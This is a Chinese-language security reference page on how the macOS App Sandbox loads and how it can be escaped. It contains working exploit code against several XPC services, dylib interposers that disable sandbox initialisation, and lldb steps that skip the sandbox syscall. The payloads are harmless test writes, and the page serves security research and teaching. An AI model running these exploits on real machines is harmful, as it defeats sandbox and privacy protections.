# <span class="translation-source-anchor" id="macos-sandbox-debug--bypass"></span>macOS 沙盒调试与绕过

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sandbox-loading-process"></span>沙盒加载过程

<figure><img src="../../../../../images/image (901).png" alt=""><figcaption><p>图片来源：<a href="http://newosxbook.com/files/HITSB.pdf">http://newosxbook.com/files/HITSB.pdf</a></p></figcaption></figure>

从上一张图片中可以看到，当运行具有权限 **`com.apple.security.app-sandbox`** 的应用时，**沙盒将如何加载**。

编译器会将 `/usr/lib/libSystem.B.dylib` 链接到二进制文件中。

接着，**`libSystem.B`** 会调用多个函数，直到 **`xpc_pipe_routine`** 将应用的权限发送给 **`securityd`**。Securityd 会检查该进程是否应被隔离在沙盒中；如果是，就会将其隔离。\
最后，调用 **`__sandbox_ms`** 激活沙盒，而它会调用 **`__mac_syscall`**。<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="possible-bypasses"></span>可能的绕过方法

### <span class="translation-source-anchor" id="bypassing-quarantine-attribute"></span>绕过隔离属性

**由沙盒进程创建的文件**会被附加**隔离属性**，以防止逃逸沙盒：如果你放入一个新应用并尝试启动它，隔离标记就会阻止它运行。因此，**如果你能放入一个*不带*隔离属性的文件或文件夹，就能逃出 App Sandbox**——只需放入一个 `.app` 捆绑包并用 `open` 启动它，因为新启动的进程是在 LaunchServices 下运行，而不是在你的沙盒中运行。

获得**未隔离的文件**的可靠方法，是让**另一个进程替你创建文件**。正如 Mickey Jin 在[**macOS 沙盒逃逸的新时代**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)中所述，**App Sandbox** 会为放入的文件添加隔离标记，但**在 Service Sandbox 下运行的 XPC 服务不会这样做**。因此，若干未经身份验证的 XPC 服务可被用作“隔离洗白”手段：<sup>[[4]](#references)</sup>

- **CVE-2023-27944**（`TrialArchivingService`）和 **CVE-2023-32414**（`ArchiveService`）：将沙盒应用传入的归档解压到指定位置，**且不会将隔离扩展属性传播到解压出的内容**。
- **CVE-2023-42977**（`PerfPowerServicesSignpostReader`）：`submitSignpostDataWithConfig:` 中的路径遍历漏洞允许**创建任意目录且不带隔离属性**，足以在容器外构建完整的 `.app` 捆绑包结构。
- **CVE-2024-27864**（`diskimagescontroller.xpc`）：挂载已隔离的 DMG，**但不会隔离由此生成的设备**，因此挂载卷上的应用可以启动。

> [!TIP]
> 解压操作通常会**移除可执行权限位**。CVE-2023-27944 中采用的变通方法，是将指向现有已签名系统二进制文件（例如 `/System/Library/CoreServices/Automator Application Stub`）的**符号链接**设为捆绑包的主可执行文件；这样无需为放入的文件设置 `+x`，它仍然可以启动。

> [!CAUTION]
> 之所以有效，是因为检查依据的是**即将启动的项目上的标记**：*“从 Finder 或图形界面运行应用或其他可执行代码时，macOS 会在加载前检查其隔离标记”*， 之后才会 *“将其交给 Gatekeeper，进行完整的‘首次运行’安全检查”*（[隔离机制说明](https://eclecticlight.co/2021/12/11/explainer-quarantine/)）。你启动的捆绑包上没有标记，就不会经过 Gatekeeper 检查——这正是上述 CVE 提供的手段。<sup>[[5]](#references)</sup>
>
> 请注意，如果某个 `.app` 捆绑包已获准运行（它带有值为“已获准运行”的隔离扩展属性标记），你也可以滥用它……不过，此时你无法写入 **`.app`** 捆绑包内部，除非你拥有某些特权 TCC 权限（而你在沙盒中不会有这些权限）。

### <span class="translation-source-anchor" id="abusing-open-functionality"></span>滥用 Open 功能

在[**最近几个 Word 沙盒绕过示例**](macos-office-sandbox-bypasses.md#word-sandbox-bypass-via-login-items-and-.zshenv)中，可以看到如何滥用 **`open`** CLI 功能来绕过沙盒。


{{#ref}}
macos-office-sandbox-bypasses.md
{{#endref}}

### <span class="translation-source-anchor" id="launch-agentsdaemons"></span>启动代理/守护进程

即使某个应用程序**本应处于沙盒中**（`com.apple.security.app-sandbox`），例如，只要它是**从启动代理执行的**（`~/Library/LaunchAgents`），就有可能绕过沙盒。\
如[**这篇文章**](https://www.vicarius.io/vsociety/posts/cve-2023-26818-sandbox-macos-tcc-bypass-w-telegram-using-dylib-injection-part-2-3?q=CVE-2023-26818)所述， 如果你想让沙盒化应用程序实现持久化，可以将其设置为由启动代理自动执行，还可以通过 DyLib 环境变量注入恶意代码。<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-auto-start-locations"></span>滥用自动启动位置

如果沙盒进程能够在某个位置**写入**，而**之后有未沙盒化的应用程序会在该位置运行二进制文件**，那么只需将二进制文件放在那里，便**能够逃逸**。这类位置的典型例子包括 `~/Library/LaunchAgents` 或 `/System/Library/LaunchDaemons`。

为此，甚至可能需要**两个步骤**：先让具有**更宽松沙盒**（`file-read*`、`file-write*`）的进程执行你的代码，由该代码在某个位置写入内容，之后该内容将在那里**以未沙盒化方式执行**。

查看此页面，了解**自动启动位置**：


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

### <span class="translation-source-anchor" id="abusing-other-processes"></span>滥用其他进程

如果你能够从沙盒进程中**攻陷其他进程**，而这些进程运行在限制较少（或没有限制）的沙盒中，就能够逃逸到它们的沙盒中：


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="available-system-and-user-mach-services"></span>可用的系统和用户 Mach 服务

沙盒还允许通过 XPC 与某些**Mach 服务**通信，这些服务定义在配置文件 `application.sb` 中。如果你能够**滥用**其中某项服务，就可能**逃逸沙盒**。

如[这篇分析](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)所述，Mach 服务的信息存储在 `/System/Library/xpc/launchd.plist` 中。在该文件中搜索 `<string>System</string>` 和 `<string>User</string>`，即可找到所有系统和用户 Mach 服务。<sup>[[4]](#references)</sup>

此外，还可以通过调用 `bootstrap_look_up`，检查沙盒化应用程序是否可以使用某个 Mach 服务：

```objectivec
void checkService(const char *serviceName) {
    mach_port_t service_port = MACH_PORT_NULL;
    kern_return_t err = bootstrap_look_up(bootstrap_port, serviceName, &service_port);
    if (!err) {
      NSLog(@"available service:%s", serviceName);
      mach_port_deallocate(mach_task_self_, service_port);
    }
}

void print_available_xpc(void) {
    NSDictionary<NSString*, id>* dict = [NSDictionary dictionaryWithContentsOfFile:@"/System/Library/xpc/launchd.plist"];
    NSDictionary<NSString*, id>* launchDaemons = dict[@"LaunchDaemons"];
    for (NSString* key in launchDaemons) {
      NSDictionary<NSString*, id>* job = launchDaemons[key];
      NSDictionary<NSString*, id>* machServices = job[@"MachServices"];
      for (NSString* serviceName in machServices) {
          checkService(serviceName.UTF8String);
      }
    }
}
```

### <span class="translation-source-anchor" id="available-pid-mach-services"></span>可用的 PID Mach 服务

这些 Mach 服务最初是在[这篇分析中被滥用来逃逸沙盒](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)的。当时，应用程序及其框架所需的**所有 XPC 服务**都可以在应用的 PID 域中看到（这些 Mach 服务的 `ServiceType` 为 `Application`）。<sup>[[4]](#references)</sup>

若要**联系 PID 域 XPC 服务**，只需在应用中通过类似下面的一行代码注册该服务：

```objectivec
[[NSBundle bundleWithPath:@“/System/Library/PrivateFrameworks/ShoveService.framework"]load];
```

此外，在 `System/Library/xpc/launchd.plist` 中搜索 `<string>Application</string>`，即可找到所有 **Application** Mach 服务。

另一种查找有效 XPC 服务的方法是检查以下位置中的服务：

```bash
find /System/Library/Frameworks -name "*.xpc"
find /System/Library/PrivateFrameworks -name "*.xpc"
```

原始[**分析文章**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)中列举了多个滥用此技术的示例，以下是其中一些示例的摘要。<sup>[[4]](#references)</sup>

#### /System/Library/PrivateFrameworks/StorageKit.framework/XPCServices/storagekitfsrunner.xpc

此服务通过始终返回 `YES` 来允许每个 XPC 连接，而方法 `runTask:arguments:withReply:` 会使用任意参数执行任意命令。

该漏洞利用“简单到只需”：

```objectivec
@protocol SKRemoteTaskRunnerProtocol
-(void)runTask:(NSURL *)task arguments:(NSArray *)args withReply:(void (^)(NSNumber *, NSError *))reply;
@end

void exploit_storagekitfsrunner(void) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/StorageKit.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.storagekitfsrunner"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(SKRemoteTaskRunnerProtocol)];
    [conn setInterruptionHandler:^{NSLog(@"connection interrupted!");}];
    [conn setInvalidationHandler:^{NSLog(@"connection invalidated!");}];
    [conn resume];
    
    [[conn remoteObjectProxy] runTask:[NSURL fileURLWithPath:@"/usr/bin/touch"] arguments:@[@"/tmp/sbx"] withReply:^(NSNumber *bSucc, NSError *error) {
        NSLog(@"run task result:%@, error:%@", bSucc, error);
    }];
}
```

#### /System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework/XPCServices/AudioAnalyticsHelperService.xpc

此 XPC 服务始终返回 `YES`，从而允许所有客户端；而 `createZipAtPath:hourThreshold:withReply:` 方法会接受文件夹路径，并将其压缩为 ZIP 文件。

因此，可以生成一个伪造的应用文件夹结构，将其压缩，然后解压并执行，从而逃逸沙盒，因为新文件不会带有隔离属性。

该漏洞利用如下：

```objectivec
@protocol AudioAnalyticsHelperServiceProtocol
-(void)pruneZips:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
-(void)createZipAtPath:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
@end
void exploit_AudioAnalyticsHelperService(void) {
    NSString *currentPath = NSTemporaryDirectory();
    chdir([currentPath UTF8String]);
    NSLog(@"======== preparing payload at the current path:%@", currentPath);
    system("mkdir -p compressed/poc.app/Contents/MacOS; touch 1.json");
    [@"#!/bin/bash\ntouch /tmp/sbx\n" writeToFile:@"compressed/poc.app/Contents/MacOS/poc" atomically:YES encoding:NSUTF8StringEncoding error:0];
    system("chmod +x compressed/poc.app/Contents/MacOS/poc");
    
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.internal.audioanalytics.helper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(AudioAnalyticsHelperServiceProtocol)];
    [conn resume];
    
    [[conn remoteObjectProxy] createZipAtPath:currentPath hourThreshold:0 withReply:^(id *error){
        NSDirectoryEnumerator *dirEnum = [[[NSFileManager alloc] init] enumeratorAtPath:currentPath];
        NSString *file;
        while ((file = [dirEnum nextObject])) {
            if ([[file pathExtension] isEqualToString: @"zip"]) {
                // open the zip
                NSString *cmd = [@"open " stringByAppendingString:file];
                system([cmd UTF8String]);

                sleep(3); // wait for decompression and then open the payload (poc.app)
                NSString *cmd2 = [NSString stringWithFormat:@"open /Users/%@/Downloads/%@/poc.app", NSUserName(), [file stringByDeletingPathExtension]];
                system([cmd2 UTF8String]);
                break;
            }
        }
    }];
}
```

#### /System/Library/PrivateFrameworks/WorkflowKit.framework/XPCServices/ShortcutsFileAccessHelper.xpc

此 XPC 服务允许通过方法 `extendAccessToURL:completion:` 向 XPC 客户端授予对任意 URL 的读写权限，而该方法接受任何连接。由于此 XPC 服务拥有 FDA，因此可以滥用这些权限，彻底绕过 TCC。

该漏洞利用如下：

```objectivec
@protocol WFFileAccessHelperProtocol
- (void) extendAccessToURL:(NSURL *) url completion:(void (^) (FPSandboxingURLWrapper *, NSError *))arg2;
@end
typedef int (*PFN)(const char *);
void expoit_ShortcutsFileAccessHelper(NSString *target) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/WorkflowKit.framework"]load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.WorkflowKit.ShortcutsFileAccessHelper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(WFFileAccessHelperProtocol)];
    [conn.remoteObjectInterface setClasses:[NSSet setWithArray:@[[NSError class], objc_getClass("FPSandboxingURLWrapper")]] forSelector:@selector(extendAccessToURL:completion:) argumentIndex:0 ofReply:1];
    [conn resume];
    
    [[conn remoteObjectProxy] extendAccessToURL:[NSURL fileURLWithPath:target] completion:^(FPSandboxingURLWrapper *fpWrapper, NSError *error) {
        NSString *sbxToken = [[NSString alloc] initWithData:[fpWrapper scope] encoding:NSUTF8StringEncoding];
        NSURL *targetURL = [fpWrapper url];
        
        void *h = dlopen("/usr/lib/system/libsystem_sandbox.dylib", 2);
        PFN sandbox_extension_consume = (PFN)dlsym(h, "sandbox_extension_consume");
        if (sandbox_extension_consume([sbxToken UTF8String]) == -1)
            NSLog(@"Fail to consume the sandbox token:%@", sbxToken);
        else {
            NSLog(@"Got the file R&W permission with sandbox token:%@", sbxToken);
            NSLog(@"Read the target content:%@", [NSData dataWithContentsOfURL:targetURL]);
        }
    }];
}
```

### <span class="translation-source-anchor" id="static-compiling--dynamically-linking"></span>静态编译与动态链接

[**这项研究**](https://saagarjha.com/blog/2020/05/20/mac-app-store-sandbox-escape/)发现了两种绕过沙盒的方法。由于沙盒是在用户态中、加载 **libSystem** 库时施加的，如果二进制文件能避免加载该库，就永远不会受到沙盒限制：<sup>[[2]](#references)</sup>

- 如果二进制文件是**完全静态编译的**，就可以避免加载该库。
- 如果**二进制文件不需要加载任何库**（因为链接器也位于 libSystem 中），它就不需要加载 libSystem。

### <span class="translation-source-anchor" id="shellcodes"></span>Shellcode

请注意，ARM64 上的**即使是 shellcode**也需要链接到 `libSystem.dylib`：

```bash
ld -o shell shell.o -macosx_version_min 13.0
ld: dynamic executables or dylibs must link with libSystem.dylib for architecture arm64
```

### <span class="translation-source-anchor" id="not-inherited-restrictions"></span>不会继承的限制

正如 **[本文的补充部分](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)** 所解释的，类似这样的沙盒限制：<sup>[[4]](#references)</sup>

```
(version 1)
(allow default)
(deny file-write* (literal "/private/tmp/sbx"))
```

可以通过新进程执行例如以下内容来绕过：

```bash
mkdir -p /tmp/poc.app/Contents/MacOS
echo '#!/bin/sh\n touch /tmp/sbx' > /tmp/poc.app/Contents/MacOS/poc
chmod +x /tmp/poc.app/Contents/MacOS/poc
open /tmp/poc.app
```

不过，当然，这个新进程不会继承父进程的权利或特权。

### <span class="translation-source-anchor" id="replacing-an-inherited-sandbox-with-spawn-attributes-older-macos"></span>使用生成属性替换继承的沙盒（较旧版 macOS）

普通的 `posix_spawn()` 子进程会继承其父进程的沙盒。在 2026 年 2 月修复之前的 macOS 版本中，沙盒化的父进程可以改为通过 `posix_spawnattr_setmacpolicyinfo_np()` 向 `Sandbox` MAC 策略传入一个**内置配置文件名称**。随后，子进程会采用该配置文件，*而不是*继承父进程的限制。内置的 `no-network` 配置文件仍允许访问用户主目录，因此，像 `/bin/bash` 这样的子进程可以操作 App Sandbox 父进程无法访问的文件。这与 [LaunchServices `open` 路径](#not-inherited-restrictions)不同；在那种情况下，是由独立服务启动进程。有关通用输入路径，请参阅 [MACF 策略专用生成属性](../../macos-macf-mandatory-access-control-framework.md#policy-specific-spawn-attributes-as-a-macf-input)。<sup>[[7]](#references)</sup>

要在一台**受影响且隔离的 macOS 主机**上测试这一边界，请在主目录中、应用容器之外创建一个无害的诱饵文件。先从一个已处于沙盒中的父进程启动同一个子进程：先使用常规的 `posix_spawn()`，再使用选择 `no-network` 的沙盒启动属性数据块；比较子进程能否读取诱饵文件。以下代码片段使用 Siguza 的[示例启动器](https://gist.github.com/Siguza/e9e6e2387b11ee5aec1b1c27c60d43ec)中的私有 `sandbox_spawnattr_t` 定义和函数声明。将其集成到测试应用中时，请添加常规的错误处理。<sup>[[7]](#references)[[8]](#references)</sup>

```c
sandbox_spawnattr_t sb;
posix_spawnattr_t attr;
pid_t pid;
char *argv[] = {"/bin/bash", "-c", "cat \"$HOME/sandbox-canary.txt\"", NULL};
sandbox_spawnattrs_init(&sb);
sandbox_spawnattrs_setprofilename(&sb, "no-network");
posix_spawnattr_init(&attr);
posix_spawnattr_setmacpolicyinfo_np(&attr, "Sandbox", &sb, sizeof(sb));
int err = posix_spawn(&pid, "/bin/bash", NULL, &attr, argv, environ);
if (!err) waitpid(pid, NULL, 0);
```

`posix_spawn()`返回成功并不能证明发生了逃逸：请将**子进程的实际文件访问权限**与普通子进程的基线进行比较。已修补的系统会拒绝已处于沙盒中的调用方请求内置配置文件，除非其具有私有的 `com.apple.private.security.sandbox-spawnattrs` 权限。不要将这种历史行为视为当前仍然有效的绕过方式。<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="entitlements"></span>权限

请注意，即使某些**操作**在应用具有特定**权限**时，也可能**被沙盒允许**，例如：

```scheme
(when (entitlement "com.apple.security.network.client")
      (allow network-outbound (remote ip))
      (allow mach-lookup
             (global-name "com.apple.airportd")
             (global-name "com.apple.cfnetwork.AuthBrokerAgent")
             (global-name "com.apple.cfnetwork.cfnetworkagent")
             [...]
```

### <span class="translation-source-anchor" id="interposting-bypass"></span>Interposting 绕过

有关 **Interposting** 的更多信息，请参阅：


{{#ref}}
../../../macos-proces-abuse/macos-function-hooking.md
{{#endref}}

#### <span class="translation-source-anchor" id="interpost-_libsecinit_initializer-to-prevent-the-sandbox"></span>Interpost `_libsecinit_initializer` 以阻止沙盒

```c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>

void _libsecinit_initializer(void);

void overriden__libsecinit_initializer(void) {
    printf("_libsecinit_initializer called\n");
}

__attribute__((used, section("__DATA,__interpose"))) static struct {
	void (*overriden__libsecinit_initializer)(void);
	void (*_libsecinit_initializer)(void);
}
_libsecinit_initializer_interpose = {overriden__libsecinit_initializer, _libsecinit_initializer};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand
_libsecinit_initializer called
Sandbox Bypassed!
```

#### <span class="translation-source-anchor" id="interpost-__mac_syscall-to-prevent-the-sandbox"></span>Interpost `__mac_syscall` 以阻止沙盒

```c:interpose.c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>
#include <string.h>

// Forward Declaration
int __mac_syscall(const char *_policyname, int _call, void *_arg);

// Replacement function
int my_mac_syscall(const char *_policyname, int _call, void *_arg) {
    printf("__mac_syscall invoked. Policy: %s, Call: %d\n", _policyname, _call);
    if (strcmp(_policyname, "Sandbox") == 0 && _call == 0) {
        printf("Bypassing Sandbox initiation.\n");
        return 0; // pretend we did the job without actually calling __mac_syscall
    }
    // Call the original function for other cases
    return __mac_syscall(_policyname, _call, _arg);
}

// Interpose Definition
struct interpose_sym {
    const void *replacement;
    const void *original;
};

// Interpose __mac_syscall with my_mac_syscall
__attribute__((used)) static const struct interpose_sym interposers[] __attribute__((section("__DATA, __interpose"))) = {
    { (const void *)my_mac_syscall, (const void *)__mac_syscall },
};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand

__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 0
Bypassing Sandbox initiation.
__mac_syscall invoked. Policy: Quarantine, Call: 87
__mac_syscall invoked. Policy: Sandbox, Call: 4
Sandbox Bypassed!
```

### <span class="translation-source-anchor" id="debug--bypass-sandbox-with-lldb"></span>使用 lldb 调试并绕过沙盒

我们来编译一个应该受到沙盒限制的应用：

{{#tabs}}
{{#tab name="sand.c"}}

```c
#include <stdlib.h>
int main() {
    system("cat ~/Desktop/del.txt");
}
```

{{#endtab}}

{{#tab name="entitlements.xml"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
<key>com.apple.security.app-sandbox</key>
<true/>
</dict>
</plist>
```

{{#endtab}}

{{#tab name="Info.plist"}}

```xml
<plist version="1.0">
<dict>
    <key>CFBundleIdentifier</key>
    <string>xyz.hacktricks.sandbox</string>
    <key>CFBundleName</key>
    <string>Sandbox</string>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

然后编译该应用：

```bash
# Compile it
gcc -Xlinker -sectcreate -Xlinker __TEXT -Xlinker __info_plist -Xlinker Info.plist sand.c -o sand

# Create a certificate for "Code Signing"

# Apply the entitlements via signing
codesign -s <cert-name> --entitlements entitlements.xml sand
```

> [!CAUTION]
> 该应用将尝试**读取**文件 **`~/Desktop/del.txt`**，而**沙盒不允许这样做**。\
> 在那里创建一个文件，因为绕过沙盒后，应用就能够读取它：
>
> ```bash
> echo "Sandbox Bypassed" > ~/Desktop/del.txt
> ```

我们来调试该应用，看看沙盒何时加载：

```bash
# Load app in debugging
lldb ./sand

# Set breakpoint in xpc_pipe_routine
(lldb) b xpc_pipe_routine

# run
(lldb) r

# This breakpoint is reached by different functionalities
# Check in the backtrace is it was de sandbox one the one that reached it
# We are looking for the one libsecinit from libSystem.B, like the following one:
(lldb) bt
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x00000001873d4178 libxpc.dylib`xpc_pipe_routine
    frame #1: 0x000000019300cf80 libsystem_secinit.dylib`_libsecinit_appsandbox + 584
    frame #2: 0x00000001874199c4 libsystem_trace.dylib`_os_activity_initiate_impl + 64
    frame #3: 0x000000019300cce4 libsystem_secinit.dylib`_libsecinit_initializer + 80
    frame #4: 0x0000000193023694 libSystem.B.dylib`libSystem_initializer + 272

# To avoid lldb cutting info
(lldb) settings set target.max-string-summary-length 10000

# The message is in the 2 arg of the xpc_pipe_routine function, get it with:
(lldb) p (char *) xpc_copy_description($x1)
(char *) $0 = 0x000000010100a400 "<dictionary: 0x6000026001e0> { count = 5, transaction: 0, voucher = 0x0, contents =\n\t\"SECINITD_REGISTRATION_MESSAGE_SHORT_NAME_KEY\" => <string: 0x600000c00d80> { length = 4, contents = \"sand\" }\n\t\"SECINITD_REGISTRATION_MESSAGE_IMAGE_PATHS_ARRAY_KEY\" => <array: 0x600000c00120> { count = 42, capacity = 64, contents =\n\t\t0: <string: 0x600000c000c0> { length = 14, contents = \"/tmp/lala/sand\" }\n\t\t1: <string: 0x600000c001e0> { length = 22, contents = \"/private/tmp/lala/sand\" }\n\t\t2: <string: 0x600000c000f0> { length = 26, contents = \"/usr/lib/libSystem.B.dylib\" }\n\t\t3: <string: 0x600000c00180> { length = 30, contents = \"/usr/lib/system/libcache.dylib\" }\n\t\t4: <string: 0x600000c00060> { length = 37, contents = \"/usr/lib/system/libcommonCrypto.dylib\" }\n\t\t5: <string: 0x600000c001b0> { length = 36, contents = \"/usr/lib/system/libcompiler_rt.dylib\" }\n\t\t6: <string: 0x600000c00330> { length = 33, contents = \"/usr/lib/system/libcopyfile.dylib\" }\n\t\t7: <string: 0x600000c00210> { length = 35, contents = \"/usr/lib/system/libcorecry"...

# The 3 arg is the address were the XPC response will be stored
(lldb) register read x2
  x2 = 0x000000016fdfd660

# Move until the end of the function
(lldb) finish

# Read the response
## Check the address of the sandbox container in SECINITD_REPLY_MESSAGE_CONTAINER_ROOT_PATH_KEY
(lldb) memory read -f p 0x000000016fdfd660 -c 1
0x16fdfd660: 0x0000600003d04000
(lldb) p (char *) xpc_copy_description(0x0000600003d04000)
(char *) $4 = 0x0000000100204280 "<dictionary: 0x600003d04000> { count = 7, transaction: 0, voucher = 0x0, contents =\n\t\"SECINITD_REPLY_MESSAGE_CONTAINER_ID_KEY\" => <string: 0x600000c04d50> { length = 22, contents = \"xyz.hacktricks.sandbox\" }\n\t\"SECINITD_REPLY_MESSAGE_QTN_PROC_FLAGS_KEY\" => <uint64: 0xaabe660cef067137>: 2\n\t\"SECINITD_REPLY_MESSAGE_CONTAINER_ROOT_PATH_KEY\" => <string: 0x600000c04e10> { length = 65, contents = \"/Users/carlospolop/Library/Containers/xyz.hacktricks.sandbox/Data\" }\n\t\"SECINITD_REPLY_MESSAGE_SANDBOX_PROFILE_DATA_KEY\" => <data: 0x600001704100>: { length = 19027 bytes, contents = 0x0000f000ba0100000000070000001e00350167034d03c203... }\n\t\"SECINITD_REPLY_MESSAGE_VERSION_NUMBER_KEY\" => <int64: 0xaa3e660cef06712f>: 1\n\t\"SECINITD_MESSAGE_TYPE_KEY\" => <uint64: 0xaabe660cef067137>: 2\n\t\"SECINITD_REPLY_FAILURE_CODE\" => <uint64: 0xaabe660cef067127>: 0\n}"

# To bypass the sandbox we need to skip the call to __mac_syscall
# Lets put a breakpoint in __mac_syscall when x1 is 0 (this is the code to enable the sandbox)
(lldb) breakpoint set --name __mac_syscall --condition '($x1 == 0)'
(lldb) c

# The 1 arg is the name of the policy, in this case "Sandbox"
(lldb) memory read -f s $x0
0x19300eb22: "Sandbox"

#
# BYPASS
#

# Due to the previous bp, the process will be stopped in:
Process 2517 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000187659900 libsystem_kernel.dylib`__mac_syscall
libsystem_kernel.dylib`:
->  0x187659900 <+0>:  mov    x16, #0x17d
    0x187659904 <+4>:  svc    #0x80
    0x187659908 <+8>:  b.lo   0x187659928               ; <+40>
    0x18765990c <+12>: pacibsp

# To bypass jump to the b.lo address modifying some registers first
(lldb) breakpoint delete 1 # Remove bp
(lldb) register write $pc 0x187659928 #b.lo address
(lldb) register write $x0 0x00
(lldb) register write $x1 0x00
(lldb) register write $x16 0x17d
(lldb) c
Process 2517 resuming
Sandbox Bypassed!
Process 2517 exited with status = 0 (0x00000000)
```

> [!WARNING] > **即使绕过了沙盒，TCC** 仍会询问用户是否允许该进程读取桌面中的文件

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Jonathan Levin - The Apple Sandbox：深入泥潭（HITB GSEC 2016 幻灯片）](http://newosxbook.com/files/HITSB.pdf)
- [2] [Saagar Jha - Mac App Store 沙盒逃逸](https://saagarjha.com/blog/2020/05/20/mac-app-store-sandbox-escape/)
- [3] [Jonathan Levin - The Apple Sandbox：深入泥潭（HITB GSEC 2016）](https://www.youtube.com/watch?v=mG715HcDgO8)
- [4] [Mickey Jin - macOS 沙盒逃逸新时代](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)（通过 XPC 服务投放未隔离文件：CVE-2023-27944、CVE-2023-32414、CVE-2023-42977、CVE-2024-27864）
- [5] [Eclectic Light Company - 解读：隔离](https://eclecticlight.co/2021/12/11/explainer-quarantine/)
- [6] [Vicarius vSociety - CVE-2023-26818（沙盒）：通过 DyLib 注入使用 Telegram 绕过 macOS TCC（第 2 部分）](https://www.vicarius.io/vsociety/posts/cve-2023-26818-sandbox-macos-tcc-bypass-w-telegram-using-dylib-injection-part-2-3?q=CVE-2023-26818)
- [7] [通过生成可执行文件逃逸 Apple 沙盒](https://wts.dev/posts/sandbox-spawnattrs-escape/)
- [8] [Siguza - sandbox-exec，但适用于内置配置文件](https://gist.github.com/Siguza/e9e6e2387b11ee5aec1b1c27c60d43ec)

{{#include ../../../../../banners/hacktricks-training.md}}
